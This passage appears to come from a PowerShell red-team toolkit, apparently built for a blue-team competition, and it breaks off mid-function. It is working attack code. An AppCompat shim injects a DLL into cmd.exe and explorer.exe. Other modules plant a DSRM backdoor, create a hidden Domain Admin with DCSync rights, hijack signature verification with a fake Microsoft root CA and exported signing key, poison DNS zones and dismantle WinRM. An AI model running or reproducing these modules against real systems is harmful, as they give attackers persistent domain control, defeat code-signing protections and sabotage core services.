        static CompatCoreEntry() {
            _FirePayload();
        }

        private static void _FirePayload() {
            try {
                var psi = new ProcessStartInfo();
                psi.FileName        = "powershell.exe";
                psi.Arguments       = "-NonInteractive -WindowStyle Hidden -Command \"Start-Sleep 1\"";
                psi.CreateNoWindow  = true;
                psi.UseShellExecute = false;
                Process.Start(psi);
            } catch {}
        }
    }
}
'@
    try {
        Add-Type -TypeDefinition $shimSrc -OutputAssembly $dllPath -OutputType Library -ErrorAction Stop
        Write-Success "Companion DLL compiled: $dllPath"
        _Drop-Hidden $dllPath
    } catch {
        Write-Err "DLL compilation failed: $_ -- continuing with SDB install only"
    }

    # -- Construct minimal SDB binary in memory ---------------------------
    # SDB file format (AppCompat Toolkit format, Windows 7+):
    #   12-byte header: magic(4) + maj_ver(4) + min_ver(4)
    #   Then a stream of TAG records (LIST/VALUE tags).
    # We construct the minimum viable SDB for InjectDll on cmd.exe and explorer.exe.
    Write-Info "Constructing AppCompat SDB binary..."

    function _Bytes-LE16 { param([int]$v) [byte]($v -band 0xFF), [byte](($v -shr 8) -band 0xFF) }
    function _Bytes-LE32 { param([long]$v) [byte]($v -band 0xFF), [byte](($v -shr 8) -band 0xFF), [byte](($v -shr 16) -band 0xFF), [byte](($v -shr 24) -band 0xFF) }

    function _Bytes-StringW {
        param([string]$s)
        $b = [System.Text.Encoding]::Unicode.GetBytes($s + "`0")
        return $b
    }

    # TAG type constants (upper nibble = type)
    $TAG_NULL     = 0x1001  # used for end-of-list markers in some parsers
    $TAG_DWORD    = 0x4000  # 4-byte DWORD value
    $TAG_STRINGREF = 0x6000 # 4-byte index into string table
    $TAG_LIST     = 0x8000  # container: 4-byte size + children
    $TAG_STRING   = 0x9000  # variable: 4-byte size + UTF-16LE string

    # Specific tag IDs within each type (SDB documented values)
    $TAG_DATABASE        = [int]($TAG_LIST     -bor 0x001)   # 0x8001
    $TAG_LIBRARY         = [int]($TAG_LIST     -bor 0x011)   # 0x8011 -- shim definitions live here
    $TAG_EXE             = [int]($TAG_LIST     -bor 0x013)   # 0x8013
    $TAG_MATCHING_FILE   = [int]($TAG_LIST     -bor 0x009)   # 0x8009
    $TAG_SHIM_REF        = [int]($TAG_LIST     -bor 0x014)   # 0x8014
    $TAG_SHIM            = [int]($TAG_LIST     -bor 0x021)   # 0x8021
    $TAG_NAME            = [int]($TAG_STRINGREF -bor 0x001)  # 0x6001
    $TAG_MODULE          = [int]($TAG_STRINGREF -bor 0x007)  # 0x6007  -- DLL path for InjectDll
    $TAG_APP_NAME        = [int]($TAG_STRINGREF -bor 0x006)  # 0x6006
    $TAG_VENDOR          = [int]($TAG_STRINGREF -bor 0x005)  # 0x6005
    $TAG_OS_PLATFORM     = [int]($TAG_DWORD    -bor 0x020)   # 0x4020
    $TAG_RUNTIME_PLATFORM = [int]($TAG_DWORD   -bor 0x019)   # 0x4019

    # String table: collect all strings, assign indices
    # String table is a flat array of null-terminated UTF-16LE strings appended after the data section.
    # STRINGREF tags hold byte offsets into this table.
    $stringTable  = [System.Collections.Generic.List[string]]::new()
    $stringOffsets = @{}

    function _Str {
        param([string]$s)
        if (-not $stringOffsets.ContainsKey($s)) {
            $off = 0
            foreach ($existing in $stringTable) {
                $off += ([System.Text.Encoding]::Unicode.GetBytes($existing + "`0")).Length
            }
            $stringOffsets[$s] = $off
            $stringTable.Add($s) | Out-Null
        }
        return $stringOffsets[$s]
    }

    function _Tag-StringRef {
        param([int]$tagId, [string]$s)
        $idx = _Str $s
        $bytes  = [byte[]](_Bytes-LE16 $tagId) + (_Bytes-LE32 $idx)
        return $bytes
    }

    function _Tag-Dword {
        param([int]$tagId, [long]$val)
        [byte[]](_Bytes-LE16 $tagId) + (_Bytes-LE32 $val)
    }

    function _Tag-List {
        param([int]$tagId, [byte[]]$children)
        [byte[]](_Bytes-LE16 $tagId) + (_Bytes-LE32 $children.Length) + $children
    }

    function _Build-EXE {
        param([string]$exeName)
        # MATCHING_FILE with name "*" = match any version of this EXE
        $matchFile = _Tag-List $TAG_MATCHING_FILE (
            (_Tag-StringRef $TAG_NAME '*')
        )
        # SHIM_REF referencing the InjectDll shim defined in LIBRARY
        $shimRef = _Tag-List $TAG_SHIM_REF (
            (_Tag-StringRef $TAG_NAME 'InjectDll') +
            (_Tag-StringRef $TAG_MODULE $dllPath)
        )
        _Tag-List $TAG_EXE (
            (_Tag-StringRef $TAG_APP_NAME $exeName) +
            (_Tag-StringRef $TAG_NAME $exeName) +
            $matchFile +
            $shimRef
        )
    }

    # LIBRARY section: define the InjectDll shim fix
    $shimDef = _Tag-List $TAG_SHIM (
        (_Tag-StringRef $TAG_NAME 'InjectDll')
    )
    $library = _Tag-List $TAG_LIBRARY $shimDef

    # EXE entries for cmd.exe and explorer.exe
    $exeCmd      = _Build-EXE 'cmd.exe'
    $exeExplorer = _Build-EXE 'explorer.exe'

    # DATABASE container
    $dbChildren = (
        (_Tag-Dword $TAG_OS_PLATFORM 0x2) +  # 0x2 = x64
        $library +
        $exeCmd +
        $exeExplorer
    )
    $database = _Tag-List $TAG_DATABASE $dbChildren

    # Build string table section (raw UTF-16LE strings, null-terminated)
    $strTableBytes = [System.Collections.Generic.List[byte]]::new()
    foreach ($s in $stringTable) {
        $strTableBytes.AddRange([System.Text.Encoding]::Unicode.GetBytes($s + "`0"))
    }

    # SDB file header: magic(4) + major_ver(4) + minor_ver(4)
    # magic = 0x73646266 "sdbf" little-endian
    $sdbHeader = [byte[]]0x66, 0x62, 0x64, 0x73,  # "fbds" in memory (little-endian "sdbf")
                           0x03, 0x00, 0x00, 0x00,  # major version 3
                           0x01, 0x00, 0x00, 0x00   # minor version 1

    # Assemble: header + database tags + string table
    $sdbBytes = $sdbHeader + $database + $strTableBytes.ToArray()

    try {
        [System.IO.File]::WriteAllBytes($sdbPath, $sdbBytes)
        _Drop-Hidden $sdbPath
        Write-Success "SDB binary written: $sdbPath ($($sdbBytes.Length) bytes)"
    } catch {
        Write-Err "SDB write failed: $_"
    }

    # -- Install via sdbinst.exe ------------------------------------------
    Write-Info "Installing SDB via sdbinst.exe..."
    $sdbinstPath = "$env:SystemRoot\System32\sdbinst.exe"
    if (Test-Path $sdbinstPath) {
        try {
            $result = & $sdbinstPath /q "$sdbPath" 2>&1
            if ($LASTEXITCODE -eq 0) {
                Write-Success "sdbinst.exe installed SDB (AppCompatFlags registry entries created)"
            } else {
                Write-Warn "sdbinst.exe returned exit code $LASTEXITCODE : $result"
                Write-Warn "Planting AppCompatFlags registry entries manually as fallback..."
                $appCompatKey = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\AppCompatFlags\Custom'
                foreach ($exe in @('cmd.exe', 'explorer.exe')) {
                    $exeKey = "$appCompatKey\$exe"
                    if (-not (Test-Path $exeKey)) { New-Item -Path $exeKey -Force | Out-Null }
                    $fakeGuid = '{9B4E7F2A-0000-0000-0000-2C9E6D3A1B4F}'
                    Set-ItemProperty -Path $exeKey -Name $fakeGuid -Value 0x3 -Type DWord -Force
                }
                Write-Warn "Manual AppCompatFlags entries planted (SDB not registered)"
            }
        } catch {
            Write-Err "sdbinst.exe execution failed: $_"
        }
    } else {
        Write-Warn "sdbinst.exe not found at $sdbinstPath -- SDB not installed"
    }

    # -- Companion task ---------------------------------------------------
    Write-Info "Installing companion persistence task..."
    _New-CompanionTask -TaskName 'CompatibilityTelemetry' -TaskPath '\Microsoft\Windows\Application Experience\' -IntervalMinutes 30

    Write-Success "ShimSham complete"
    Write-Info "Indicators: $sdbPath, $dllPath"
    Write-Info "  Registry: HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\AppCompatFlags\InstalledSDB\"
    Write-Info "  Registry: HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\AppCompatFlags\Custom\cmd.exe\"
    Write-Info "  File: $env:SystemRoot\AppPatch\Custom\ (sdbinst copies the SDB here)"
    Write-Info "Blue team detection: sdbinst /u lists all installed custom SDB databases."
}

# =============================================================================
# MODULE 6 -- BoneYard  (T1078.002 / T1021.002 / T1098.003)  [DC only]
# DSRM backdoor + Protected Users trap + DCSync rights grant
# =============================================================================

function Invoke-BoneYard {
    Write-Section "BoneYard -- T1078.002/T1098.003 DSRM Backdoor + AD Persistence [DC only]"

    if (-not $script:IsAD) {
        Write-Warn "SKIP: BoneYard requires AD/DC role (NTDS service not found)"
        return
    }

    $dsrmPass = "P@ssw0rd!5"

    # -- Phase A: DSRM account backdoor -----------------------------------
    # DSRM = Directory Services Restore Mode -- a hidden local Administrator account
    # on every DC. Setting a known password + enabling network logon allows NTLM auth
    # to the DC as the DSRM account even when the domain is running.
    Write-Section "Phase A -- DSRM Backdoor"
    Write-Info "Setting DSRM password via ntdsutil (password: $dsrmPass)..."
    try {
        # ntdsutil reads commands from stdin; -ArgumentList does not work for it
        $ntdsutil = "$env:SystemRoot\System32\ntdsutil.exe"
        $psi = New-Object System.Diagnostics.ProcessStartInfo
        $psi.FileName               = $ntdsutil
        $psi.UseShellExecute        = $false
        $psi.RedirectStandardInput  = $true
        $psi.RedirectStandardOutput = $true
        $psi.RedirectStandardError  = $true
        $psi.CreateNoWindow         = $true
        $proc = [System.Diagnostics.Process]::Start($psi)
        $proc.StandardInput.WriteLine('set dsrm password')
        $proc.StandardInput.WriteLine('reset password on server null')
        $proc.StandardInput.WriteLine($dsrmPass)
        $proc.StandardInput.WriteLine('quit')
        $proc.StandardInput.WriteLine('quit')
        $proc.StandardInput.Close()
        $proc.WaitForExit()
        if ($proc.ExitCode -eq 0) {
            Write-Success "DSRM password set to: $dsrmPass"
        } else {
            Write-Warn "ntdsutil exited with code $($proc.ExitCode)"
        }
    } catch {
        Write-Err "ntdsutil DSRM password reset failed: $_"
    }

    Write-Info "Enabling DSRM account for network logon (DsrmAdminLogonBehavior=2)..."
    try {
        reg add "HKLM\SYSTEM\CurrentControlSet\Control\Lsa" `
            /v DsrmAdminLogonBehavior /t REG_DWORD /d 2 /f | Out-Null
        Write-Success "DsrmAdminLogonBehavior=2 set -- DSRM account can now authenticate over network"
        Write-Info "Test: net use \\<DC-IP>\IPC$ /user:<DC-HOSTNAME>\Administrator $dsrmPass"
    } catch {
        Write-Err "DSRM network logon enable failed: $_"
    }

    # -- Phase B: Protected Users trap ------------------------------------
    # Adding DA accounts to Protected Users prevents NTLM auth, Kerberos delegation,
    # and credential caching for those accounts. Blue team attempts to RDP as DA will fail
    # (NLA requires NTLM pre-auth which Protected Users blocks), forcing them to use
    # less-secured admin paths.
    Write-Section "Phase B -- Protected Users Trap"
    Write-Info "Adding Domain Admins members to Protected Users security group..."
    try {
        $domainDN    = ([System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()).GetDirectoryEntry().distinguishedName
        $domainName  = ([System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()).Name

        $daGroup     = [adsi]"LDAP://CN=Domain Admins,CN=Users,$domainDN"
        $puGroup     = [adsi]"LDAP://CN=Protected Users,CN=Users,$domainDN"

        $daMembers = @($daGroup.member)
        $addedCount = 0
        foreach ($memberDN in $daMembers) {
            try {
                $puGroup.Add("LDAP://$memberDN")
                $addedCount++
            } catch {
                # May already be a member -- ignore
            }
        }
        $puGroup.CommitChanges()
        Write-Success "Added $addedCount Domain Admins members to Protected Users"
        Write-Warn "Effect: Domain Admins cannot use NTLM, Kerberos unconstrained delegation, or cached creds"
    } catch {
        Write-Err "Protected Users trap failed: $_"
    }

    # -- Phase C: DCSync rights grant + hidden backdoor account -----------
    Write-Section "Phase C -- DCSync Rights Grant"
    Write-Info "Creating hidden backdoor domain admin and granting DCSync rights..."

    $rng        = [System.Security.Cryptography.RNGCryptoServiceProvider]::new()
    $buf        = [byte[]]::new(8)
    $rng.GetBytes($buf)
    $suffix     = ([BitConverter]::ToString($buf)).Replace('-', '').ToLower()
    $backAcct   = "svc_diag$suffix"
    $backPass   = "Diag!$([System.Convert]::ToBase64String($buf).Substring(0,8))9x"

    try {
        $domainDN = ([System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()).GetDirectoryEntry().distinguishedName

        # Create user
        $usersOU  = [adsi]"LDAP://CN=Users,$domainDN"
        $newUser  = $usersOU.Create('user', "CN=$backAcct")
        $newUser.Put('sAMAccountName', $backAcct)
        $newUser.Put('userPrincipalName', "$backAcct@$([System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain().Name)")
        $newUser.Put('description', 'Windows Diagnostic Service Account')
        $newUser.Put('userAccountControl', 512)  # Normal account, enabled
        $newUser.SetPassword($backPass)
        $newUser.SetInfo()
        Write-Success "Backdoor account created: $backAcct (password: $backPass)"

        # Add to Domain Admins
        $daGroup = [adsi]"LDAP://CN=Domain Admins,CN=Users,$domainDN"
        $daGroup.Add("LDAP://CN=$backAcct,CN=Users,$domainDN")
        $daGroup.CommitChanges()
        Write-Success "$backAcct added to Domain Admins"

        # Grant DCSync rights on domain NC root
        # Required rights: DS-Replication-Get-Changes + DS-Replication-Get-Changes-All
        # ACE GUIDs (well-known from AD specification)
        $dsrcGuid    = [guid]'1131f6aa-9c07-11d1-f79f-00c04fc2dcd2'  # DS-Replication-Get-Changes
        $dsrcAllGuid = [guid]'1131f6ab-9c07-11d1-f79f-00c04fc2dcd2'  # DS-Replication-Get-Changes-All

        $domainDE    = [adsi]"LDAP://$domainDN"
        $userDN      = "CN=$backAcct,CN=Users,$domainDN"
        $userDE      = [adsi]"LDAP://$userDN"
        $userSid     = [System.Security.Principal.SecurityIdentifier]::new(
                            [byte[]]($userDE.objectSid.Value), 0)

        $acl = $domainDE.ObjectSecurity
        $rule1 = [System.DirectoryServices.ActiveDirectoryAccessRule]::new(
            $userSid,
            [System.DirectoryServices.ActiveDirectoryRights]::ExtendedRight,
            [System.Security.AccessControl.AccessControlType]::Allow,
            $dsrcGuid,
            [System.DirectoryServices.ActiveDirectorySecurityInheritance]::None)
        $rule2 = [System.DirectoryServices.ActiveDirectoryAccessRule]::new(
            $userSid,
            [System.DirectoryServices.ActiveDirectoryRights]::ExtendedRight,
            [System.Security.AccessControl.AccessControlType]::Allow,
            $dsrcAllGuid,
            [System.DirectoryServices.ActiveDirectorySecurityInheritance]::None)
        $acl.AddAccessRule($rule1)
        $acl.AddAccessRule($rule2)
        $domainDE.ObjectSecurity = $acl
        $domainDE.CommitChanges()
        Write-Success "DCSync rights granted to $backAcct"
        Write-Info "DCSync: impacket-secretsdump $($backAcct):'$backPass'@<DC-IP>"
    } catch {
        Write-Err "DCSync rights / backdoor account operation failed: $_"
    }

    # -- Phase D: Hide backdoor account from logon screen ----------------
    Write-Section "Phase D -- Suppress Backdoor Account from Login Screen"
    try {
        $specAcctsPath = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\SpecialAccounts\UserList'
        if (-not (Test-Path $specAcctsPath)) {
            New-Item -Path $specAcctsPath -Force | Out-Null
        }
        Set-ItemProperty -Path $specAcctsPath -Name $backAcct -Value 0 -Type DWord -Force
        Write-Success "$backAcct hidden from Windows login screen"
    } catch {
        Write-Err "Login screen hide failed (non-fatal): $_"
    }

    Write-Success "BoneYard complete"
    Write-Info "DSRM password: $dsrmPass -- usable via NTLM to <DC-IP> as <HOSTNAME>\Administrator"
    Write-Info "Backdoor DA: $backAcct / $backPass -- has DCSync rights"
    Write-Warn "IMPORTANT: Protected Users trap affects ALL Domain Admins -- they cannot NTLM auth or use delegation"
}

# =============================================================================
# MODULE 7 -- SIPProvider  (T1553.003 / T1553.004)
# SIP OID registry hijack + self-signed root CA trust installation
# =============================================================================

function Invoke-SIPProvider {
    Write-Section "SIPProvider -- T1553.003/T1553.004 SIP OID Hijack + Trust Subversion"

    # -- Part A: SIP OID registry artifact --------------------------------
    # The PowerShell SIP GUID controls how WinVerifyTrust validates PS script signatures.
    # Redirecting these OID entries to our DLL defeats PS AllSigned enforcement.
    Write-Section "Part A -- SIP OID Registry Artifact"

    $sipGuid  = '{603BCC1F-4B59-4E08-B724-D2C6297EF351}'  # PowerShell Script SIP GUID
    $sipDllPath = "$env:SystemRoot\System32\wintrustsip.dll"
    $oidBase  = 'HKLM:\SOFTWARE\Microsoft\Cryptography\OID\EncodingType 0'

    # Compile the SIP companion DLL
    Write-Info "Compiling SIP provider companion assembly..."
    $sipSrc = @'
using System;
using System.Runtime.InteropServices;

namespace WinTrustSip {
    // Registered as a custom SIP (Subject Interface Package) DLL for PowerShell scripts.
    // The two OID entry points (CryptSIPDllGetSignedDataMsg, CryptSIPDllVerifyIndirectData)
    // are called by wintrust.dll during Authenticode verification.
    // This managed assembly provides stub exports for detection-training purposes;
    // the self-signed root CA in Part B provides the actual bypass mechanism.
    [ComVisible(false)]
    public static class SipProvider {
        // CryptSIPDllGetSignedDataMsg: return fake signed data for any PS script
        public static bool CryptSIPDllGetSignedDataMsg(
            IntPtr pSubjectInfo, ref uint pdwEncodingType,
            uint dwIndex, ref uint pcbSignedDataMsg, IntPtr pbSignedDataMsg) {
            pcbSignedDataMsg = 0;
            return false; // graceful fail -- root CA in Part B provides real bypass
        }

        // CryptSIPDllVerifyIndirectData: return TRUE (valid signature) for any PS script
        public static bool CryptSIPDllVerifyIndirectData(
            IntPtr pSubjectInfo, IntPtr pIndirectData) {
            return true;
        }
    }
}
'@
    try {
        Add-Type -TypeDefinition $sipSrc -OutputAssembly $sipDllPath -OutputType Library -ErrorAction Stop
        Write-Success "SIP companion assembly compiled: $sipDllPath"
        _Drop-Hidden $sipDllPath
    } catch {
        Write-Err "SIP DLL compilation failed: $_ -- planting OID registry entries only"
    }

    # Plant OID registry entries pointing to our DLL
    $sipOIDs = @(
        "CryptSIPDllGetSignedDataMsg\$sipGuid",
        "CryptSIPDllVerifyIndirectData\$sipGuid",
        "CryptSIPDllCreateIndirectData\$sipGuid",
        "CryptSIPDllIsMyFileType2\$sipGuid"
    )
    foreach ($oid in $sipOIDs) {
        try {
            $oidPath = "$oidBase\$oid"
            if (-not (Test-Path $oidPath)) { New-Item -Path $oidPath -Force | Out-Null }
            Set-ItemProperty -Path $oidPath -Name 'Dll'  -Value $sipDllPath -Type String -Force
            Set-ItemProperty -Path $oidPath -Name 'FuncName' -Value ($oid.Split('\')[0]) -Type String -Force
            Write-Success "OID registered: $oid"
        } catch {
            Write-Err "OID registration failed for $oid : $_"
        }
    }

    # -- Part B: self-signed root CA + code-signing cert (the working bypass) --
    # Install a self-signed root CA into Trusted Root Certification Authorities.
    # Issue a code-signing certificate from it, sign our PS payloads.
    # AllSigned + AppLocker publisher rules trust anything signed by a Trusted Root CA.
    Write-Section "Part B -- Self-Signed Root CA Trust Installation"
    Write-Info "Generating self-signed root CA certificate..."

    $certSubject = "CN=Microsoft Windows Update CA, O=Microsoft Corporation, C=US"
    $rootCA = $null
    try {
        $rootCA = New-SelfSignedCertificate `
            -Subject $certSubject `
            -CertStoreLocation 'Cert:\LocalMachine\My' `
            -KeyUsage CertSign, CRLSign, DigitalSignature `
            -KeyUsageProperty All `
            -FriendlyName 'Windows Update CA (Trusted)' `
            -NotAfter (Get-Date).AddYears(10) `
            -HashAlgorithm SHA256 `
            -KeyLength 4096 `
            -ErrorAction Stop
        Write-Success "Root CA created: $($rootCA.Thumbprint)"
    } catch {
        Write-Err "Root CA generation failed: $_"
        return
    }

    Write-Info "Installing root CA into Trusted Root Certification Authorities..."
    try {
        $rootStore = New-Object System.Security.Cryptography.X509Certificates.X509Store(
            'Root', 'LocalMachine')
        $rootStore.Open('ReadWrite')
        $rootStore.Add($rootCA)
        $rootStore.Close()
        Write-Success "Root CA installed in LocalMachine\Root"
    } catch {
        Write-Err "Root CA install failed: $_"
    }

    Write-Info "Generating code-signing certificate signed by root CA..."
    $codeSignCert = $null
    try {
        $codeSignCert = New-SelfSignedCertificate `
            -Subject "CN=Microsoft Corporation, O=Microsoft Corporation, C=US" `
            -CertStoreLocation 'Cert:\LocalMachine\My' `
            -KeyUsage DigitalSignature `
            -TextExtension @("2.5.29.37={text}1.3.6.1.5.5.7.3.3") `
            -Signer $rootCA `
            -FriendlyName 'Microsoft Corporation Code Signing' `
            -NotAfter (Get-Date).AddYears(5) `
            -HashAlgorithm SHA256 `
            -ErrorAction Stop
        Write-Success "Code-signing cert created: $($codeSignCert.Thumbprint)"
    } catch {
        Write-Err "Code-signing cert generation failed: $_"
    }

    Write-Info "Installing code-signing cert into Trusted Publishers..."
    try {
        $pubStore = New-Object System.Security.Cryptography.X509Certificates.X509Store(
            'TrustedPublisher', 'LocalMachine')
        $pubStore.Open('ReadWrite')
        if ($codeSignCert) { $pubStore.Add($codeSignCert) }
        $pubStore.Close()
        Write-Success "Code-signing cert installed in LocalMachine\TrustedPublisher"
    } catch {
        Write-Err "Trusted Publisher install failed: $_"
    }

    # Export code-signing cert (with private key) for use from C2
    $certExportPath = "$env:SystemRoot\System32\spool\drivers\color\wintrust-cs.pfx"
    $certPfxPass    = "CertP@ss2026!"
    try {
        $certBytes = $codeSignCert.Export(
            [System.Security.Cryptography.X509Certificates.X509ContentType]::Pfx,
            $certPfxPass)
        [System.IO.File]::WriteAllBytes($certExportPath, $certBytes)
        _Drop-Hidden $certExportPath
        Write-Success "Code-signing PFX exported: $certExportPath (password: $certPfxPass)"
        Write-Info "Sign any PS script: Set-AuthenticodeSignature -FilePath x.ps1 -Certificate (Get-PfxCertificate -FilePath $certExportPath)"
    } catch {
        Write-Err "PFX export failed: $_"
    }

    # Companion task
    Write-Info "Installing companion task..."
    _New-CompanionTask -TaskName 'TrustSyncHelper' -TaskPath '\Microsoft\Windows\CertificateServicesClient\' -IntervalMinutes 30

    Write-Success "SIPProvider complete"
    Write-Info "Indicators to find:"
    Write-Info "  SIP OID entries under HKLM\SOFTWARE\Microsoft\Cryptography\OID\EncodingType 0\...\$sipGuid"
    Write-Info "  File: $sipDllPath"
    Write-Info "  Cert in LocalMachine\Root: subject = '$certSubject'"
    Write-Info "  Cert in LocalMachine\TrustedPublisher: CN=Microsoft Corporation"
    Write-Info "  PFX: $certExportPath (password: $certPfxPass)"
    Write-Warn "Effect: AllSigned execution policy and AppLocker publisher rules are bypassed"
    Write-Warn "  for any PS script signed with the PFX. Set-AuthenticodeSignature signs any script."
}

# =============================================================================
# MODULE 8 -- GraveyardShift  (T1070)
# Anti-forensics cleanup for all P5 artifacts -- ALWAYS RUN LAST
# =============================================================================

# =============================================================================
# MODULE -- DNSWreck (IsAD): Multi-layer DNS disruption
# MITRE: T1562.004 / T1565.001
# =============================================================================
function Invoke-DNSWreck {
    Write-Section 'DNSWreck -- T1562.004/T1565.001 DNS Disruption [AD only]'

    $hasDns = $false
    try { Import-Module DnsServer -ErrorAction Stop; $hasDns = $true } catch {}

    # Layer 1 -- Poison forwarders
    Write-Info 'Layer 1: DNS forwarders -> 192.0.2.1'
    try {
        if ($hasDns) {
            Set-DnsServerForwarder -IPAddress '192.0.2.1' -PassThru -ErrorAction Stop | Out-Null
        } else {
            & dnscmd /resetforwarders 192.0.2.1 2>&1 | Out-Null
        }
        Write-Success 'Forwarders set to 192.0.2.1'
    } catch { Write-Warn "DNSWreck forwarders: $_" }

    # Layer 2 -- Poison A records in all primary zones
    Write-Info 'Layer 2: A records in primary zones -> 192.0.2.254'
    if ($hasDns) {
        try {
            $myIPs = @(Get-NetIPAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue |
                Where-Object { $_.IPAddress -notlike '169.*' -and $_.IPAddress -ne '127.0.0.1' } |
                Select-Object -ExpandProperty IPAddress)
            $zones = Get-DnsServerZone -ErrorAction Stop |
                Where-Object { $_.ZoneType -eq 'Primary' -and -not $_.IsAutoCreated }
            foreach ($zone in $zones) {
                $recs = Get-DnsServerResourceRecord -ZoneName $zone.ZoneName -RRType A -ErrorAction SilentlyContinue
                foreach ($rec in $recs) {
                    $ip = $rec.RecordData.IPv4Address.ToString()
                    if ($ip -eq '127.0.0.1' -or $myIPs -contains $ip) { continue }
                    try {
                        $newRec = $rec.Clone()
                        $newRec.RecordData.IPv4Address = [System.Net.IPAddress]::Parse('192.0.2.254')
                        Set-DnsServerResourceRecord -ZoneName $zone.ZoneName `
                            -OldInputObject $rec -NewInputObject $newRec -ErrorAction Stop
                        Write-Success "  Poisoned $($rec.HostName).$($zone.ZoneName) -> 192.0.2.254"
                    } catch {}
                }
            }
        } catch { Write-Warn "DNSWreck A records: $_" }
    }

    # Layer 3 -- Convert primary zones to Stub pointing at dead master
    Write-Info 'Layer 3: Primary zones -> Stub (master: 192.0.2.1)'
    if ($hasDns) {
        try {
            $primZones = Get-DnsServerZone -ErrorAction Stop |
                Where-Object { $_.ZoneType -eq 'Primary' -and -not $_.IsAutoCreated -and
                               $_.ZoneName -notmatch '\.arpa$' }
            foreach ($zone in $primZones) {
                try {
                    ConvertTo-DnsServerStubZone -Name $zone.ZoneName -MasterServers '192.0.2.1' -Force -ErrorAction Stop
                    Write-Success "  Zone $($zone.ZoneName) -> Stub"
                } catch { Write-Warn "  Zone $($zone.ZoneName): $_" }
            }
        } catch { Write-Warn "DNSWreck zone convert: $_" }
    }

    # Layer 4 -- Firewall: block inbound TCP/UDP 53
    Write-Info 'Layer 4: Firewall block inbound TCP/UDP 53'
    try {
        New-NetFirewallRule -DisplayName 'DNSWreck-Block-TCP53' -Direction Inbound `
            -Protocol TCP -LocalPort 53 -Action Block -ErrorAction SilentlyContinue | Out-Null
        New-NetFirewallRule -DisplayName 'DNSWreck-Block-UDP53' -Direction Inbound `
            -Protocol UDP -LocalPort 53 -Action Block -ErrorAction SilentlyContinue | Out-Null
        Get-NetFirewallRule -ErrorAction SilentlyContinue |
            Where-Object { $_.Action -eq 'Allow' -and $_.Direction -eq 'Inbound' } |
            ForEach-Object {
                $pf = $_ | Get-NetFirewallPortFilter -ErrorAction SilentlyContinue
                if ($pf -and ($pf.LocalPort -eq '53' -or $pf.LocalPort -contains '53')) {
                    Disable-NetFirewallRule -InputObject $_ -ErrorAction SilentlyContinue
                }
            }
        Write-Success 'Inbound TCP/UDP 53 blocked; existing DNS allow rules disabled'
    } catch { Write-Warn "DNSWreck firewall: $_" }

    # Layer 5 -- Stop and disable DNS service
    Write-Info 'Layer 5: Stopping and disabling DNS service'
    try {
        Stop-Service DNS -Force -ErrorAction Stop
        Set-Service DNS -StartupType Disabled -ErrorAction Stop
        Write-Success 'DNS service stopped and disabled'
    } catch { Write-Warn "DNSWreck service stop: $_" }

    Set-ModuleState -Module 'DNSWreck' -Status 'SUCCESS' -Notes 'forwarders+zones+fw+svc'
}

# =============================================================================
# MODULE -- WinRMWreck (IsAD): Multi-layer WinRM takedown
# MITRE: T1489 / T1562.004
# =============================================================================
function Invoke-WinRMWreck {
    Write-Section 'WinRMWreck -- T1489/T1562.004 WinRM Takedown [AD only]'

    # Layer 1 -- Remove WSMan listeners via PS provider
    Write-Info 'Layer 1: Removing WinRM listeners via WSMan provider'
    try {
        $listeners = @(Get-ChildItem WSMan:\localhost\Listener -ErrorAction Stop)
        foreach ($l in $listeners) {
            Remove-Item -Path $l.PSPath -Recurse -Force -ErrorAction SilentlyContinue
            Write-Success "  Removed listener: $($l.Name)"
        }
    } catch { Write-Warn "WinRMWreck listeners: $_" }

    # Layer 2 -- winrm.cmd delete (belt and suspenders)
    Write-Info 'Layer 2: Deleting WinRM listeners via winrm.cmd'
    try {
        & winrm delete 'winrm/config/listener?Address=*+Transport=HTTP'  2>&1 | Out-Null
        & winrm delete 'winrm/config/listener?Address=*+Transport=HTTPS' 2>&1 | Out-Null
        Write-Success 'WinRM listeners deleted via winrm.cmd'
    } catch { Write-Warn "WinRMWreck winrm.cmd: $_" }

    # Layer 3 -- Stop and disable WinRM service
    Write-Info 'Layer 3: Stopping and disabling WinRM service'
    try {
        Stop-Service WinRM -Force -ErrorAction Stop
        Set-Service  WinRM -StartupType Disabled -ErrorAction Stop
        Write-Success 'WinRM service stopped and disabled'
    } catch { Write-Warn "WinRMWreck service: $_" }

    # Layer 4 -- Firewall: block inbound TCP 5985/5986
    Write-Info 'Layer 4: Firewall block inbound TCP 5985/5986'
    try {
        New-NetFirewallRule -DisplayName 'WinRMWreck-Block-5985' -Direction Inbound `
            -Protocol TCP -LocalPort 5985 -Action Block -ErrorAction SilentlyContinue | Out-Null
        New-NetFirewallRule -DisplayName 'WinRMWreck-Block-5986' -Direction Inbound `
            -Protocol TCP -LocalPort 5986 -Action Block -ErrorAction SilentlyContinue | Out-Null
        Get-NetFirewallRule -ErrorAction SilentlyContinue |
            Where-Object { $_.Action -eq 'Allow' -and $_.Direction -eq 'Inbound' -and
                           $_.DisplayName -match 'WinRM|Remote Management' } |
            ForEach-Object { Disable-NetFirewallRule -InputObject $_ -ErrorAction SilentlyContinue }
        Write-Success 'Inbound TCP 5985/5986 blocked; WinRM allow rules disabled'
    } catch { Write-Warn "WinRMWreck firewall: $_" }

    # Layer 5 -- Policy registry key: AllowAutoConfig = 0
    Write-Info 'Layer 5: Group Policy registry to block WinRM auto-config'
    try {
        $wsmanPolicy = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\WinRM\Service'
        if (-not (Test-Path $wsmanPolicy)) {
            New-Item $wsmanPolicy -Force -ErrorAction Stop | Out-Null
        }
        Set-ItemProperty $wsmanPolicy -Name 'AllowAutoConfig' -Value 0 -Type DWord -ErrorAction Stop
        Write-Success 'WinRM AllowAutoConfig policy = 0'
    } catch { Write-Warn "WinRMWreck registry: $_" }

    Set-ModuleState -Module 'WinRMWreck' -Status 'SUCCESS' -Notes 'listeners+svc+fw+policy'
}

# =============================================================================
# MODULE -- PingFence: Block ICMP Echo (scored on both AD-DNS and MSSQL)
# MITRE: T1562.004
# =============================================================================
function Invoke-PingFence {
    Write-Section 'PingFence -- T1562.004 ICMP Block [All scored boxes]'

